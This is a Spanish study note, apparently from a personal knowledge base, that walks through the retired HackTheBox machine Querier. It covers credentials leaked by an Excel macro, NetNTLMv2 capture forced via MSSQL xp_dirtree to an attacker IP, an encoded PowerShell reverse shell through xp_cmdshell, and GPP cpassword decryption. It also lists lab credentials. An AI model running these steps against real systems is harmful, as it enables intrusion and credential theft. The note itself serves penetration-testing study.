---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Querier"
formato: máquina
leido: 
aliases:
  - HTB Querier
  - Querier
tags:
  - dominio/ad
  - plataforma/windows
---

# @htb-querier

## De qué va

Máquina **Querier** de HackTheBox (Windows, Media, retirada). Cadena **SMB → SYSTEM**: un `.xlsm` en un share filtra creds de MSSQL, desde MSSQL **robo un hash NetNTLMv2** de una cuenta mejor, con `xp_cmdshell` ejecuto, y el root es una **contraseña GPP** cacheada.

## Cadena en una línea

`smbclient -N` → share `Reports` con `Currency Volume Report.xlsm` → macro (`olevba`/`strings vbaProject.bin`) filtra `reporting:PcwTWTHRwryjc$c6` (MSSQL) → `xp_dirtree \\attacker\share` fuerza **NetNTLMv2** de `mssql-svc` → **Responder** + `john` → `corporate568` → `mssql-svc` es **sysadmin** → `xp_cmdshell` → shell → **PowerUp** halla `Groups.xml` (GPP) → descifro `cpassword` (clave AES pública, MS14-025) → `Administrator` → `psexec`.

## Foothold — macro de Excel y robo de NetNTLMv2

> **Técnica:** [[SMB - matriz de referencia]] · [[MSSQL - matriz de referencia]] · [[Coerción de autenticación - robo de NetNTLM]] · [[Envenenamiento de resolución de nombres]]
>
> 1. `smbclient -N //.../Reports` → `.xlsm`. `olevba` (o `unzip` + `strings xl/vbaProject.bin`) saca la cadena de conexión: `reporting:PcwTWTHRwryjc$c6`.
> 2. `impacket-mssqlclient reporting:...@... -windows-auth`. No es sysadmin (falla `xp_cmdshell`), pero fuerzo auth SMB:
>    ```sql
>    EXEC xp_dirtree '\\10.10.14.x\share';
>    ```
>    **Responder** captura el NetNTLMv2 de `mssql-svc`; `john --wordlist=rockyou` → `corporate568`.
> 3. **Confirma:** reconecto como `mssql-svc`, `SELECT IS_SRVROLEMEMBER('sysadmin')` = 1.

^foothold

## Shell — xp_cmdshell

> **Técnica:** [[MSSQL - matriz de referencia]] · [[MOC - Shells]]
>
> 1. `enable_xp_cmdshell` y reverse shell Nishang en memoria. Si las comillas rompen, `powershell -enc` (UTF-16LE + base64):
>    ```sql
>    xp_cmdshell "powershell -enc SQBFAFgA..."
>    ```
> 2. **Confirma:** shell `htb\mssql-svc`; `user.txt`.

^shell

## Root — contraseña GPP cacheada

> **Técnica:** [[Enumeración de privesc Windows - matriz de referencia]] · [[Contraseña GPP - cpassword (MS14-025)]]
>
> 1. `PowerUp.ps1` (`Invoke-AllChecks`) halla `Groups.xml` cacheado con `cpassword` del `Administrator`.
> 2. **MS14-025:** `cpassword` usa una **clave AES de 32 bytes pública**. Descifro con un script (`AES-CBC`, IV nulo) → `MyUnclesAreMarioAndLuigi!!1!`.
> 3. **Confirma:** `impacket-psexec Administrator:...@...` → `NT AUTHORITY\SYSTEM`; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[MSSQL - matriz de referencia]] · [[Coerción de autenticación - robo de NetNTLM]] · [[Contraseña GPP - cpassword (MS14-025)]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-querier`)
- [ ] Candidato a zettel: **robo de NetNTLMv2 desde MSSQL** (`xp_dirtree`/`xp_fileexist` a UNC) incluso sin sysadmin. Vale para la matriz de coerción.
- [ ] Candidato a zettel: **GPP cpassword / MS14-025** (clave AES pública, `Groups.xml` cacheado). Enlace naranja arriba.

## Notas

Dos clásicos de AD en un box fácil-medio: **MSSQL puede coaccionar auth** aunque el usuario no tenga privilegios (de ahí sale la cuenta sysadmin), y **GPP guarda passwords descifrables** con una clave que Microsoft publicó al parchear MS14-025. Secuencia transferible: creds débiles → robo de hash → creds fuertes → secreto cacheado.
